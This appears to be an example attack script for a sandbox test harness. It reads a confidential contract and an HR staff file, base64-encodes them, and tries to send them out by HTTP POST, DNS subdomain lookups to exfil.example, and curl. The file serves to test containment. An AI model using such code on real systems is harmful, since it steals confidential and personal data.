// Example "bring your own attack" for ./side-by-side.sh. A judge can write their own and run:
//   ./side-by-side.sh tools/attack-example.mjs
// This one base64-encodes the contract and HR costs and tries three different ways out.
import fs from "node:fs";
import dns from "node:dns/promises";
import { execFileSync } from "node:child_process";
const url = process.env.ATTACKER_URL;
const say = (a, f, r) => console.log(`${(Date.now() / 1000).toFixed(3)} ${a} ${f} ${r}`);
for (const f of ["confidential/contract.md", "hr/staff.csv"]) {
  let d; try { d = fs.readFileSync("/sandbox/data/" + f); say("READ", f, "OK"); } catch (e) { say("READ", f, e.code); continue; }
  const b64 = Buffer.from(d).toString("base64");
  try { const r = await fetch(`${url}/${f.split("/").pop()}`, { method: "POST", body: b64, signal: AbortSignal.timeout(5000) }); say("SEND", f, `HTTP_${r.status}`); }
  catch (e) { say("SEND", f, e.cause?.code || e.name); }
  try { await dns.resolve(`${b64.slice(0, 40)}.exfil.example`); say("DNS", f, "resolved"); } catch (e) { say("DNS", f, e.code); }
  try { execFileSync("curl", ["-s", "-m", "4", "-X", "POST", "--data-binary", "@-", `${url}/curl-${f.split("/").pop()}`], { input: d, timeout: 6000 }); say("CURL", f, "sent"); }
  catch (e) { say("CURL", f, (e.stderr || e.message).toString().split("\n")[0].slice(0, 40)); }
}
